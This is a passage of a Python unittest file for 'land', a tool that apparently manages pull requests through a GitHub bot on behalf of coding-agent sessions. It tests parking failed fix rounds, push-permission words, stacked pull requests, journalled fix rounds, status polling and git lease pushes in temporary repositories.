            ("POST", "https://api.github.com/graphql"), ("POST", "issues/12/comments"), ("DELETE", "issues/12/labels/land%3Ano-review"),
            ("DELETE", "issues/12/labels/land%3Ano-preview"), ("POST", "issues/12/labels"), ("POST", "pulls/12/requested_reviewers")])
        self.assertEqual(calls[2][2]["body"], (
            '<!-- land:journal v1 {"head": "' + H + '", "kind": "parked"} -->\n'
            "Parked: 2 fix rounds did not get this pull request through, so land stops here and pushes nothing more.\n\n"
            "Still failing on 111111111111: test\n\n"
            "- Round 1 (ci, answering 222222222222): test. Tried: fix(app): a\n"
            "- 444444444444: a receipt that does not parse, counted as a round\n\n"
            "Auto-merge is off. To hand it back to land, remove the `land:parked` label and run `land.py next cychien/site#12`; "
            "or take it over by hand."))
        self.assertEqual((calls[5][2], calls[6][2]), ({"labels": ["land:parked"]}, {"reviewers": ["cychien"]}))
        send, calls = fake_send([(200, {}), (200, {}), (200, {}), (422, {"message": "Reviews may only be requested from collaborators"})])
        refused = dataclasses.replace(s, armed=False, journal=(model.Parked(H),))
        why = github.Bot(SITE, gateway=minted("ghs_w"), send=send).park(refused, model.Park(("test",), s.receipts, ("cychien",)))
        self.assertEqual(why, "POST repos/cychien/site/pulls/12/requested_reviewers: HTTP 422: Reviews may only be requested from collaborators")
        self.assertEqual([(c[0], c[1].split("/repos/cychien/site/")[-1]) for c in calls], [
            ("DELETE", "issues/12/labels/land%3Ano-review"), ("DELETE", "issues/12/labels/land%3Ano-preview"), ("POST", "issues/12/labels"),
            ("POST", "pulls/12/requested_reviewers")])
        now_parked = dataclasses.replace(refused, labels=frozenset({"land:parked"}))
        self.assertEqual(planned(now_parked).actions, (model.RequestReview(("cychien",)),))
        self.assertEqual(planned(now_parked, request=steward.Request(request_reviews=False)).actions, ())
        self.assertEqual(planned(dataclasses.replace(now_parked, reviews=(model.Review("cychien", "COMMENTED", H),))).actions, ())
        send, calls = fake_send([])
        parked = dataclasses.replace(s, armed=False, labels=frozenset({"land:parked"}), journal=(model.Parked(H),),
                                     review_requested=frozenset({"cychien"}))
        github.Bot(SITE, gateway=minted("ghs_w"), send=send).park(parked, model.Park(("test",), s.receipts, ("cychien",)))
        self.assertEqual(calls, [])


class Mode(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        patcher = unittest.mock.patch.dict("os.environ", {"LAND_HOME": tmp.name})
        patcher.start()
        self.addCleanup(patcher.stop)

    def test_the_cli_binds_its_pull_request_and_an_unbound_bypass_and_keeps_the_hooks_fields(self):
        self.assertEqual(mode.load("claude", "s1"), model.Mode())
        target = mode.path("claude", "s1")
        target.parent.mkdir(parents=True)
        target.write_text(json.dumps({"entry": {"by": "ship it", "at": "t0"}, "bypass": {"phrase": "skip review", "at": "t1"}, "briefed": True}))
        bound = mode.bind("claude", "s1", REF, model.PRClass.PENDING)
        self.assertEqual(bound, model.Mode(entry=model.Entry("ship it", "t0"), bypass=model.Bypass("skip review", "t1", REF), pr=REF,
                                           cls=model.PRClass.PENDING))
        self.assertTrue(json.loads(target.read_text())["briefed"])
        self.assertEqual(mode.bind("claude", "s1", REF, model.PRClass.HELD).bypass.pr, REF)
        self.assertTrue(mode.finish("claude", "s1", model.Outcome.MERGED, REF))
        ended = mode.load("claude", "s1")
        self.assertEqual((ended.outcome, ended.bypass, mode.in_flight(ended)), (model.Outcome.MERGED, None, False))
        fresh = mode.bind("claude", "s1", model.PRRef(SITE, 13), model.PRClass.PENDING)
        self.assertEqual(fresh, model.Mode(pr=model.PRRef(SITE, 13), cls=model.PRClass.PENDING))

    def test_a_run_that_ends_late_never_ends_a_newer_landing_or_overwrites_land_off(self):
        mode.bind("claude", "s4", model.PRRef(SITE, 13), model.PRClass.PENDING)
        self.assertFalse(mode.finish("claude", "s4", model.Outcome.MERGED, REF))
        self.assertEqual(mode.load("claude", "s4"), model.Mode(pr=model.PRRef(SITE, 13), cls=model.PRClass.PENDING))
        with mode.change("claude", "s4") as data:
            data["outcome"] = "off"
        self.assertFalse(mode.finish("claude", "s4", model.Outcome.MERGED, model.PRRef(SITE, 13)))
        self.assertEqual(mode.load("claude", "s4").outcome, model.Outcome.OFF)
        self.assertTrue(mode.finish("claude", "s5", model.Outcome.LOCAL, None))
        self.assertEqual(mode.load("claude", "s5").outcome, model.Outcome.LOCAL)

    def test_a_marker_that_does_not_parse_reads_as_outside_land_mode(self):
        target = mode.path("codex", "t")
        target.parent.mkdir(parents=True)
        target.write_text("{not json")
        self.assertEqual(mode.load("codex", "t"), model.Mode())

    def test_only_push_merge_ship_or_land_allow_an_ungated_push(self):
        verdicts = {word: mode.may_push(model.Mode(entry=model.Entry(word, "t"))) for word in
                    ("push", "Push it", "推上去", "merge", "ship it", "/land", "/land 12", "commit", "開 PR", "發 PR")}
        self.assertEqual(verdicts, {"push": True, "Push it": True, "推上去": True, "merge": True, "ship it": True, "/land": True,
                                    "/land 12": True, "commit": False, "開 PR": False, "發 PR": False})
        self.assertFalse(mode.may_push(model.Mode(entry=model.Entry("push", "t"), outcome=model.Outcome.MERGED)))

    def test_the_session_comes_from_the_flag_else_the_agents_environment(self):
        self.assertEqual(mode.session_of_caller("codex:abc"), ("codex", "abc"))
        with unittest.mock.patch.dict("os.environ", {"CLAUDE_CODE_SESSION_ID": "", "CODEX_THREAD_ID": "th", "GEMINI_SESSION_ID": ""}):
            self.assertEqual(mode.session_of_caller(), ("codex", "th"))
        with self.assertRaises(ValueError):
            mode.session_of_caller("nocolon")

    def test_status_is_clear_with_no_landing_and_held_ok_needs_a_live_watch(self):
        self.assertEqual(steward.status("/", None, ("claude", "s2")), (0, {"pr": None, "class": None, "outcome": None, "in_flight": False}))
        mode.bind("claude", "s2", REF, model.PRClass.HELD)
        flight = {"pr": "cychien/site#12", "class": "held", "outcome": None, "in_flight": True}
        self.assertEqual(steward.status("/", None, ("claude", "s2"), held_ok=True)[0], 1)
        with unittest.mock.patch.object(siblings, "sentinel_alive", lambda agent, session, pr: (agent, session, pr) == ("claude", "s2", REF)):
            self.assertEqual(steward.status("/", None, ("claude", "s2")), (1, flight))
            self.assertEqual(steward.status("/", None, ("claude", "s2"), held_ok=True), (0, {**flight, "watched": True}))

    def test_landed_since_needs_this_runs_landing(self):
        """Review finding 10 and fix review: before the run's first `next`, a marker an earlier run left, and `/land
        off` all fail the check; an outcome or a pull request bound after the run started passes."""
        empty = {"pr": None, "class": None, "outcome": None, "in_flight": False}
        with unittest.mock.patch.object(mode.time, "time", return_value=100.0):
            mode.finish("claude", "s9", model.Outcome.MERGED, None)
        self.assertEqual(steward.status("/", None, ("claude", "s9"), held_ok=True, landed_since=200.0), (1, {**empty, "outcome": "merged"}))
        mode.leave("claude", "s8")
        self.assertEqual(steward.status("/", None, ("claude", "s8"), held_ok=True, landed_since=0.0)[0], 1)
        with unittest.mock.patch.object(mode.time, "time", return_value=300.0):
            mode.enter("claude", "s9", model.Entry("ship it", "t"))
            mode.finish("claude", "s9", model.Outcome.NOTHING, None)
        self.assertEqual(steward.status("/", None, ("claude", "s9"), held_ok=True, landed_since=200.0), (0, {**empty, "outcome": "nothing"}))
        with unittest.mock.patch.object(mode.time, "time", return_value=400.0):
            mode.bind("claude", "s7", REF, model.PRClass.PENDING)
        self.assertTrue(mode.landed_since("claude", "s7", 400.0))
        self.assertFalse(mode.landed_since("claude", "s7", 401.0))
        with unittest.mock.patch.object(hooks.time, "time", return_value=1234.9):
            self.assertIn("status --held-ok --landed-since 1234` as its check", hooks.run_briefing(hooks.cli()))


class FakeBot:
    """What `watch` and `status` ask of a Bot, answering from a list of snapshots."""

    login = "cychien-land[bot]"

    def __init__(self, *answers):
        self.answers = list(answers)

    def rest(self, access, method, path, body=None, ok=()):
        return 200, {"content": base64.b64encode(SITE_CONFIG.to_text().encode()).decode()}

    def default_branch(self):
        return "trunk"

    def snapshot(self, number, required):
        answer = self.answers.pop(0)
        if isinstance(answer, Exception):
            raise answer
        return answer


LAYERS = (model.StackLayer(1, 11, "land/one", P, model.PRState.OPEN), model.StackLayer(2, 12, "feat-x", H, model.PRState.OPEN),
          model.StackLayer(3, 13, "land/three", R1, model.PRState.OPEN))
STACKED = model.Stack(9, 2, "main", LAYERS)
STACKED_LABEL = frozenset({model.LABEL_STACKED})


class Stacks(unittest.TestCase):
    """A stacked layer in next: the relay alone moves a stack on GitHub; next opens, links, fixes, and restacks."""

    def test_no_stacked_layer_is_armed_or_updated_on_github_by_next(self):
        for s in (snap(stack=STACKED, labels=STACKED_LABEL, armed=False), snap(stack=STACKED, labels=STACKED_LABEL, behind=True), snap(stack=STACKED, labels=STACKED_LABEL, armed=False, behind=True)):
            p = planned(s)
            self.assertFalse(any(isinstance(a, (model.Arm, model.UpdateBranch)) for a in p.actions), p)
            self.assertNotIn(steward.classify(s, SITE_CONFIG).cls, (model.PRClass.UNARMED, model.PRClass.BEHIND))
        self.assertEqual(steward.classify(snap(armed=False), SITE_CONFIG).cls, model.PRClass.UNARMED)

    def test_an_unlinked_pull_request_on_a_lower_branch_is_linked_or_waits_saying_why(self):
        unlinked = snap(base="land/one")
        self.assertEqual(planned(unlinked, below=11), model.Plan((model.LinkStack(11),)))
        refused = planned(unlinked, below=11, request=steward.Request(unlinked="HTTP 422: stacks are not enabled"))
        self.assertIsInstance(refused.instruction, model.Wait)
        self.assertIn("GitHub would not stack it on the pull request below (HTTP 422: stacks are not enabled)", refused.instruction.why)
        self.assertIn("no open pull request of the bot has land/one", planned(unlinked).instruction.why)

    def test_restack_and_a_rebased_branch_are_carried_out_without_an_agent(self):
        self.assertEqual(planned(snap(stack=STACKED, labels=STACKED_LABEL, base="land/one"), request=steward.Request(restack=True)),
                         model.Plan((model.RestackLocal(12, "feat-x", H, "land/one"),)))
        rewritten = workspace.Track(True, False, False, ())
        self.assertEqual(planned(snap(stack=STACKED, labels=STACKED_LABEL, checks=checks(test="failed")), t=rewritten),
                         model.Plan((model.SyncRewritten("feat-x", H),)))
        self.assertIsInstance(planned(snap(checks=checks(test="failed")), t=rewritten).instruction, model.Commit)

    def test_a_stacked_layer_the_agent_rewrote_is_pushed_as_its_fix_round_not_synced_back(self):
        rewrote = workspace.Track(True, False, False, (FIX,), rewrote=True)
        red = snap(stack=STACKED, labels=STACKED_LABEL, checks=checks(test="failed"))
        self.assertEqual(planned(red, t=rewrote), model.Plan((model.PushFix("feat-x", model.FixReceipt(1, "ci", H, ("test",), ("fix(app): handle an empty cart",))),)))
        self.assertIsInstance(planned(snap(checks=checks(test="failed")), t=rewrote).instruction, model.Commit)

    def test_a_journalled_round_whose_rebase_push_failed_is_pushed_again_never_parked(self):
        first = model.FixReceipt(1, "ci", P, ("test",), ("fix: one",))
        second = model.FixReceipt(2, "ci", H, ("test",), ("rebased onto main",))
        red = snap(stack=STACKED, labels=STACKED_LABEL, checks=checks(test="failed"),
                   receipts=(model.PushedReceipt(R1, first, journalled=True), model.PushedReceipt(R2, second, journalled=True)))
        self.assertEqual(planned(red, l=local(head=P), t=workspace.Track(True, False, False, (), rewrote=True)),
                         model.Plan((model.PushFix("feat-x", second),)))

    def test_a_stacked_layer_without_its_label_is_labelled_and_only_labelled(self):
        self.assertEqual(planned(snap(stack=STACKED)), model.Plan((model.LinkStack(11),)))
        done = []
        bot = types.SimpleNamespace(login="cychien-land[bot]", label=lambda n, add=(), remove=(): done.append(("label", n, add)),
                                    link_stack=lambda below, above: done.append(("link", below, above)),
                                    snapshot=lambda n, req: done.append(("snapshot", n)))
        line, _ = steward.apply(model.LinkStack(11), bot, local(), snap(stack=STACKED))
        self.assertEqual(done, [("label", 12, (model.LABEL_STACKED,))])
        self.assertIn("labelled land:stacked", line)

    def test_a_clean_rebase_of_a_stacked_layer_is_pushed_though_no_commit_is_new_by_patch(self):
        rebased = workspace.Track(True, False, False, (), rewrote=True)
        moved = local(head=P)
        self.assertEqual(planned(snap(stack=STACKED, labels=STACKED_LABEL), l=moved, t=rebased), model.Plan((model.Push("feat-x", P),)))
        fix = planned(snap(stack=STACKED, labels=STACKED_LABEL, conflicting=True), l=moved, t=rebased)
        self.assertEqual(fix.actions[0].receipt.tried, ("rebased onto main",))

    def test_a_journalled_round_answers_a_thread_only_once_one_of_its_commits_is_on_the_pr(self):
        pending = model.PushedReceipt("8" * 40, model.FixReceipt(1, "review", P, ("x",), ("fix: rename",), (("PRRT_1", "PRRC_1"),)), journalled=True)
        moved_by_others = snap(threads=(thread(),), receipts=(pending,), subjects=frozenset({"feat(app): add x"}))
        self.assertEqual(steward.answered(moved_by_others), ())
        landed = dataclasses.replace(moved_by_others, subjects=frozenset({"feat(app): add x", "fix: rename"}))
        self.assertEqual(steward.answered(landed), ("PRRT_1",))

    def test_a_dirty_checkout_of_a_branch_github_rebased_is_asked_to_commit_never_to_merge(self):
        dirty = planned(snap(stack=STACKED, labels=STACKED_LABEL, checks=checks(test="failed")), l=local(dirty=True), t=workspace.Track(True, False, False, ()))
        self.assertIsInstance(dirty.instruction, model.Commit)
        self.assertIn("never merged", dirty.instruction.why)
        self.assertNotIn("git merge", dirty.instruction.why)

    def test_a_stacked_layers_conflict_is_rebased_never_merged(self):
        conflicted = snap(stack=STACKED, labels=STACKED_LABEL, base="land/one", conflicting=True)
        fix = planned(conflicted).instruction
        self.assertIsInstance(fix, model.Fix)
        self.assertIn("git rebase origin/land/one", fix.how)
        self.assertNotIn("merge origin", fix.how)


class StackReview(unittest.TestCase):
    """The phase 3 review's findings, each as the behavior that answers it."""

    class Bot:
        login = "cychien-land[bot]"

        def __init__(self, below=None):
            self.done, self.below = [], below

        def push(self, root, branch, head, default_branch, lease=None):
            self.done.append(("push", branch, head, lease))

        def journal(self, snap, entry, text):
            self.done.append(("journal", entry))
            return True

        def snapshot(self, number, required):
            return self.below

    def test_a_round_whose_push_never_landed_answers_no_thread(self):
        pending = snap(threads=(thread(),), receipts=(receipt(1, R1, prior=H, cause="review", answers=(("PRRT_1", "PRRC_1"),)),))
        self.assertEqual(steward.answered(pending), ())
        landed = snap(threads=(thread(),), receipts=(receipt(1, R1, prior=P, cause="review", answers=(("PRRT_1", "PRRC_1"),)),))
        self.assertEqual(steward.answered(landed), ("PRRT_1",))

    def test_a_round_records_at_most_twenty_commit_subjects(self):
        many = tuple(workspace.Unpushed(f"{i:040x}", f"fix: step {i}", f"fix: step {i}") for i in range(25))
        p = planned(snap(checks=checks(test="failed")), t=dataclasses.replace(ON_BRANCH, unpushed=many))
        self.assertEqual(p.actions[0].receipt.tried, tuple(f"fix: step {i}" for i in range(5, 25)))

    def test_a_rewritten_stacked_layer_is_pushed_with_a_lease_whatever_its_class(self):
        bot = self.Bot()
        l = workspace.Local(root="/nowhere", repo=SITE, branch="feat-x", head=P, default_branch="main", dirty=False, ahead=(), config=SITE_CONFIG)
        with unittest.mock.patch.object(steward.workspace, "is_ancestor", return_value=False):
            steward.apply(model.Push("feat-x", P), bot, l, snap(stack=STACKED, labels=STACKED_LABEL))
            steward.apply(model.Push("feat-x", P), bot, l, snap())
        self.assertEqual(bot.done, [("push", "feat-x", P, H), ("push", "feat-x", P, None)])

    def test_only_the_bots_layers_above_are_restacked(self):
        layers = (model.StackLayer(1, 11, "feat-x", H, model.PRState.OPEN, "cychien-land[bot]"),
                  model.StackLayer(2, 12, "theirs", R1, model.PRState.OPEN, "someone"))
        bot = self.Bot()
        l = workspace.Local(root="/nowhere", repo=SITE, branch="feat-x", head=P, default_branch="main", dirty=False, ahead=(), config=SITE_CONFIG)
        line = steward.restack_above(bot, l, snap(stack=model.Stack(9, 1, "main", layers)), H, P)
        self.assertEqual((line, bot.done), ("restacked nothing; #12 is someone's and is left alone", []))

    def test_a_lower_pr_disarmed_for_a_link_github_refuses_is_armed_again(self):
        bot = github.Bot.__new__(github.Bot)
        done = []
        answers = {("read", "GET", "pulls/11"): (200, {"number": 11, "auto_merge": {"merge_method": "squash"}, "head": {"sha": H}}),
                   ("write", "POST", "stacks"): (422, {"message": "Stacked pull requests are not enabled for this repository"})}
        bot.rest = lambda access, method, path, body=None, ok=(): answers[(access, method, path)]
        bot.disarm = lambda n: done.append(("disarm", n))
        bot.arm = lambda n, head, merge_if_clean: done.append(("arm", n, head, merge_if_clean))
        self.assertEqual(bot.link_stack(11, 12), "HTTP 422: Stacked pull requests are not enabled for this repository")
        self.assertEqual(done, [("disarm", 11), ("arm", 11, H, True)])
        answers[("read", "GET", "pulls/11")][1]["labels"] = [{"name": policy.LABEL_DO_NOT_MERGE}]
        done.clear()
        bot.link_stack(11, 12)
        self.assertEqual(done, [("disarm", 11), ("arm", 11, H, False)])

    def test_a_refused_link_reads_the_lower_pr_again_before_it_arms_it(self):
        bot = github.Bot.__new__(github.Bot)
        done = []
        reads = iter([(200, {"number": 11, "auto_merge": {"merge_method": "squash"}, "head": {"sha": H}, "labels": []}),
                      (200, {"number": 11, "auto_merge": None, "head": {"sha": H}, "labels": [{"name": policy.LABEL_DO_NOT_MERGE}]})])
        bot.rest = lambda access, method, path, body=None, ok=(): next(reads) if method == "GET" else (422, {"message": "no"})
        bot.disarm = lambda n: done.append(("disarm", n))
        bot.arm = lambda n, head, merge_if_clean: done.append(("arm", n, head, merge_if_clean))
        bot.link_stack(11, 12)
        self.assertEqual(done, [("disarm", 11), ("arm", 11, H, False)])

    def test_a_pr_about_to_join_a_stack_journals_the_rounds_only_its_receipt_commits_carry(self):
        mine = model.FixReceipt(1, "ci", P, ("test",), ("fix: a",))
        kept = model.FixReceipt(2, "ci", R1, ("test",), ("fix: b",))
        below = snap(receipts=(model.PushedReceipt(R1, mine), model.PushedReceipt(R2, kept)), journal=(model.Round(kept, R2),))
        bot = self.Bot(below)
        self.assertEqual(steward.migrate_receipts(bot, 11), 1)
        self.assertEqual(bot.done, [("journal", model.Round(mine, R1))])


class RoundJournal(unittest.TestCase):
    """A fix round is journalled before its push, once, and the push carries only the agent's commits."""

    def test_of_two_rounds_from_one_head_the_one_whose_push_landed_is_kept(self):
        failed = model.Round(model.FixReceipt(1, "ci", H, ("test",), ("fix: a",), (("T1", "c1"),)), R1)
        landed = model.Round(model.FixReceipt(1, "ci", H, ("test",), ("fix: b",), (("T1", "c2"),)), R2)
        kept = github.rounds_of((), (failed, landed), lambda p: model.landed(p, frozenset(), frozenset({"fix: b"})))
        self.assertEqual([(r.commit, r.receipt.tried) for r in kept], [(R2, ("fix: b",))])
        self.assertEqual([r.commit for r in github.rounds_of((), (failed, landed))], [R1])
        same = model.Round(model.FixReceipt(1, "ci", H, ("test",), ("fix: a",), (("T1", "c2"),)), R2)
        by_id = github.rounds_of((), (failed, same), lambda p: model.landed(p, frozenset({R2}), frozenset({"fix: a"})))
        self.assertEqual([r.commit for r in by_id], [R2])

    class Bot:
        login = "cychien-land[bot]"

        def __init__(self):
            self.done = []

        def journal(self, snap, entry, text):
            self.done.append(("journal", entry))
            return True

        def push(self, root, branch, head, default_branch, lease=None):
            self.done.append(("push", branch, head))

    def test_the_round_is_written_then_the_head_is_pushed_and_a_retry_writes_no_second_one(self):
        local = workspace.Local(root="/nowhere", repo=SITE, branch="feat-x", head=P, default_branch="main", dirty=False, ahead=(), config=SITE_CONFIG)
        mine = model.FixReceipt(1, "ci", H, ("test",), ("fix(app): handle an empty cart",))
        bot = self.Bot()
        with unittest.mock.patch.object(steward.workspace, "out", return_value="fix(app): handle an empty cart"):
            line, _ = steward.apply(model.PushFix("feat-x", mine), bot, local, snap())
            self.assertEqual(bot.done, [("journal", model.Round(mine, P)), ("push", "feat-x", P)])
            bot.done.clear()
            steward.apply(model.PushFix("feat-x", mine), bot, local, snap(receipts=(model.PushedReceipt(P, mine),)))
        self.assertEqual(bot.done, [("push", "feat-x", P)])
        self.assertIn("recorded in the journal", line)


class Settle(unittest.TestCase):
    def test_a_stale_read_after_a_push_is_read_again_until_github_shows_the_pushed_head(self):
        naps = []
        fresh = snap(head=P)
        got = steward.settled(FakeBot(snap(), snap(), fresh), 12, ("test",), lambda s: s.head == P, sleep=naps.append)
        self.assertEqual((got, naps), (fresh, [1.5, 1.5]))

    def test_it_gives_up_after_its_tries_and_never_waits_without_an_expectation_or_on_a_closed_pull_request(self):
        naps = []
        got = steward.settled(FakeBot(*[snap()] * 9), 12, (), lambda s: False, sleep=naps.append)
        self.assertEqual((got, len(naps)), (snap(), 8))
        self.assertEqual(steward.settled(FakeBot(snap()), 12, (), None, sleep=self.fail), snap())
        merged = snap(state=model.PRState.MERGED)
        self.assertEqual(steward.settled(FakeBot(merged), 12, (), lambda s: False, sleep=self.fail), merged)

    def test_the_log_tail_ends_at_the_last_error_line_not_the_runners_cleanup(self):
        log = "setup\n##[group]Run test ! -f src/FAIL\n##[error]Process completed with exit code 1.\nPost job cleanup.\ngit config\n"
        self.assertEqual(steward.log_tail(log, lines=2), "##[group]Run test ! -f src/FAIL\n##[error]Process completed with exit code 1.")
        self.assertEqual(steward.log_tail("a\nb\nc\n", lines=2), "b\nc")


class Watch(unittest.TestCase):
    CONFIG = model.RepoConfig(model.RepoMode.GATED)

    def baseline(self, s):
        return steward.fingerprint(s, steward.classify(s, self.CONFIG))

    def test_it_waits_while_nothing_moved_and_acts_on_a_change_or_on_work_for_next(self):
        pending = snap(checks=checks(test="pending"))
        base = self.baseline(pending)
        with tempfile.TemporaryDirectory() as away:
            self.assertEqual(steward.watch(REF, base, away, FakeBot(pending)), (8, "cychien/site#12 is pending, unchanged"))
            self.assertEqual(steward.watch(REF, base, away, FakeBot(snap())), (0, "cychien/site#12 changed and is ready: run next"))
            self.assertEqual(steward.watch(REF, base, away, FakeBot(snap(checks=checks(test="failed")))), (0, "cychien/site#12 is ci-red: run next"))
            self.assertEqual(steward.watch(REF, base, away, FakeBot(github.GitHubError("GitHub answered 502", 502, transient=True))),
                             (8, "cychien/site#12: could not read it this time (GitHub answered 502); still waiting"))
            self.assertEqual(steward.watch(REF, base, away, FakeBot(github.NotGated("not installed", 404, "not_installed"))),
                             (0, "cychien/site#12: not installed; run next"))

    def test_status_of_a_pull_request_passes_once_it_is_terminal(self):
        with tempfile.TemporaryDirectory() as away:
            merged = snap(state=model.PRState.MERGED, merged_at="2026-12-01T10:00:00Z")
            self.assertEqual(steward.status(away, REF, None, bot=FakeBot(merged)), (0, {
                "pr": "cychien/site#12", "class": "merged", "url": "https://github.com/cychien/site/pull/12", "merged_at": "2026-12-01T10:00:00Z",
                "repo": "cychien/site", "files": ["src/app.py"], "base": "main", "head": H, "default_branch": "trunk", "stack_base": None}))
            self.assertEqual(steward.status(away, REF, None, bot=FakeBot(snap()))[0], 1)

    def test_the_default_branch_is_read_from_the_repository_with_a_read_token(self):
        bot = github.Bot.__new__(github.Bot)
        bot.repo = SITE
        asked = []
        answers = [{"default_branch": "trunk", "name": "site"}, {"message": "no"}]
        bot._request = lambda access, method, path, **kw: asked.append((access, method, path)) or (200, answers.pop(0), {})
        self.assertEqual(bot.default_branch(), "trunk")
        with self.assertRaises(github.GitHubError) as raised:
            bot.default_branch()
        self.assertEqual(str(raised.exception), "GET repos/cychien/site named no default branch")
        self.assertEqual(asked, [("read", "GET", "repos/cychien/site")] * 2)


class GitRepos(unittest.TestCase):
    """A bare origin at a path that names github.com/cychien/site, a clone of it, and git with no user config."""

    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.tmp = pathlib.Path(tmp.name)
        (self.tmp / "gitconfig").write_text("")
        env = {"GIT_CONFIG_GLOBAL": str(self.tmp / "gitconfig"), "GIT_CONFIG_NOSYSTEM": "1", "GIT_AUTHOR_NAME": "t",
               "GIT_AUTHOR_EMAIL": "t@example.com", "GIT_COMMITTER_NAME": "t", "GIT_COMMITTER_EMAIL": "t@example.com",
               "LAND_HOME": str(self.tmp / "land")}
        patcher = unittest.mock.patch.dict("os.environ", env)
        patcher.start()
        self.addCleanup(patcher.stop)
        self.origin = self.tmp / "github.com" / "cychien" / "site.git"
        self.origin.parent.mkdir(parents=True)
        self.git(self.tmp, "init", "--quiet", "--bare", "-b", "main", str(self.origin))
        seed = self.tmp / "seed"
        self.git(self.tmp, "clone", "--quiet", str(self.origin), str(seed))
        (seed / ".github").mkdir()
        config = {"version": 1, "mode": "gated", "design": ["design/**"], "checks": ["test"]}
        (seed / ".github" / "land.json").write_text(json.dumps(config))
        (seed / "README.md").write_text("site\n")
        self.git(seed, "add", ".")
        self.git(seed, "commit", "--quiet", "-m", "chore: start")
        self.git(seed, "push", "--quiet", "origin", "main")
        self.work = self.tmp / "work"
        self.git(self.tmp, "clone", "--quiet", str(self.origin), str(self.work))

    def git(self, cwd, *args):
        return subprocess.run(["git", "-C", str(cwd), *args], capture_output=True, text=True, check=True).stdout.strip()

    def commit(self, name, text, subject):
        (self.work / name).parent.mkdir(parents=True, exist_ok=True)
        (self.work / name).write_text(text)
        self.git(self.work, "add", name)
        self.git(self.work, "commit", "--quiet", "-m", subject)
        return self.git(self.work, "rev-parse", "HEAD")


class Workspace(GitRepos):
    def test_read_local_knows_the_repository_the_default_branch_and_its_config(self):
        self.commit("src/app.py", "x\n", "feat(app): add x")
        (self.work / "notes.txt").write_text("draft\n")
        found = workspace.read_local(str(self.work))
        self.assertEqual((found.repo, found.default_branch, found.branch, found.dirty, found.ahead),
                         (SITE, "main", "main", True, ("feat(app): add x",)))
        self.assertEqual(found.config, model.RepoConfig(model.RepoMode.GATED, design=("design/**",), checks=("test",)))

    def test_the_config_knows_previews_are_on_once_app_json_version_2_is_on_the_default_branch(self):
        self.assertEqual((workspace.read_local(str(self.work)).config.previews, workspace.read_local(str(self.work)).config.required),
                         (None, ("test",)))
        self.commit(".preview/app.json", '{"version": 2, "targets": []}\n', "chore(preview): add the setup")
        self.assertFalse(workspace.read_local(str(self.work), fetch_default=False).config.previews)
        self.git(self.work, "push", "--quiet", "origin", "main")
        self.git(self.work, "fetch", "--quiet", "origin")
        found = workspace.read_local(str(self.work), fetch_default=False)
        self.assertEqual((found.config.previews, found.config.required, found.previews, found.fly_previews),
                         ("sprite", ("test", "preview/boot"), "sprite", False))

    def test_the_retired_fly_workflow_on_the_default_branch_turns_nothing_on(self):
        self.commit(".github/workflows/land-preview.yml", "name: land-preview\n", "ci: previews")
        self.git(self.work, "push", "--quiet", "origin", "main")
        found = workspace.read_local(str(self.work))
        self.assertEqual((found.config.previews, found.config.required, found.previews, found.fly_previews),
                         (None, ("test",), None, True))

    def test_work_on_the_default_branch_moves_with_its_commits_and_the_default_branch_goes_back(self):
        head = self.commit("src/app.py", "x\n", "feat(app): add x")
        (self.work / "notes.txt").write_text("draft\n")
        found = workspace.read_local(str(self.work))
        name = workspace.branch_name(found, "feat(app): add x")
        workspace.move_to_branch(found, name)
        moved = workspace.read_local(str(self.work))
        self.assertEqual((name, moved.branch, moved.head, moved.dirty), ("land/add-x", "land/add-x", head, True))
        self.assertEqual(self.git(self.work, "rev-parse", "main"), self.git(self.work, "rev-parse", "origin/main"))
        self.assertEqual(workspace.branch_name(moved, "feat(app): add x"), "land/add-x-2")

    def test_track_lists_the_commits_the_pull_request_lacks(self):
        self.git(self.work, "switch", "--quiet", "-c", "feat-x")
        pushed = self.commit("src/app.py", "x\n", "feat(app): add x")
        self.git(self.work, "push", "--quiet", "origin", "feat-x")
        self.commit("src/app.py", "y\n", "fix(app): handle an empty cart")
        found = workspace.read_local(str(self.work))
        tracked = workspace.track(found, "feat-x", pushed)
        self.assertEqual((tracked.on_branch, tracked.has_remote, tracked.behind_remote, [u.subject for u in tracked.unpushed]),
                         (True, True, False, ["fix(app): handle an empty cart"]))
        self.assertEqual(workspace.track(workspace.read_local(str(self.work)), "main", pushed), workspace.Track(False, False, False, ()))

    def test_a_layer_restacks_onto_a_rewritten_layer_below_in_a_scratch_worktree_or_reports_a_conflict(self):
        self.git(self.work, "switch", "--quiet", "-c", "lower")
        old_lower = self.commit("a.txt", "a\n", "lower: a")
        self.git(self.work, "switch", "--quiet", "-c", "upper")
        upper = self.commit("b.txt", "b\n", "upper: b")
        self.git(self.work, "switch", "--quiet", "lower")
        self.git(self.work, "commit", "--quiet", "--amend", "-m", "lower: a, reworded")
        new_lower = self.git(self.work, "rev-parse", "HEAD")
        moved = workspace.restack(str(self.work), upper, new_lower, old_lower)
        self.assertEqual(self.git(self.work, "log", "--format=%s", f"{new_lower}..{moved}"), "upper: b")
        self.assertEqual(self.git(self.work, "rev-parse", "HEAD"), new_lower)
        self.assertEqual(self.git(self.work, "worktree", "list").count("\n"), 0)
        self.git(self.work, "switch", "--quiet", "upper")
        clash = self.commit("a.txt", "upper's a\n", "upper: a too")
        self.git(self.work, "switch", "--quiet", "lower")
        changed = self.commit("a.txt", "lower's new a\n", "lower: a again")
        self.assertIsNone(workspace.restack(str(self.work), clash, changed, old_lower))

    def test_the_lease_push_form_replaces_a_remote_that_still_holds_the_lease_and_refuses_one_that_moved(self):
        remote = self.tmp / "lease.git"
        self.git(self.tmp, "init", "--quiet", "--bare", str(remote))
        a = self.commit("a.txt", "a\n", "a")
        self.git(self.work, "push", "--quiet", str(remote), f"{a}:refs/heads/layer")
        b = self.commit("b.txt", "b\n", "b, pushed by someone else")
        self.git(self.work, "push", "--quiet", str(remote), f"{b}:refs/heads/layer")
        self.git(self.work, "reset", "--quiet", "--hard", a)
        c = self.commit("c.txt", "c\n", "c, the rewrite")
        lease = lambda held: subprocess.run(["git", "-C", str(self.work), "push", "--quiet", "--no-verify", f"--force-with-lease=refs/heads/layer:{held}",
                                             str(remote), f"{c}:refs/heads/layer"], capture_output=True)
        self.assertNotEqual(lease(a).returncode, 0)
        self.assertEqual(self.git(remote, "rev-parse", "layer"), b)
        self.assertEqual(lease(b).returncode, 0)
        self.assertEqual(self.git(remote, "rev-parse", "layer"), c)

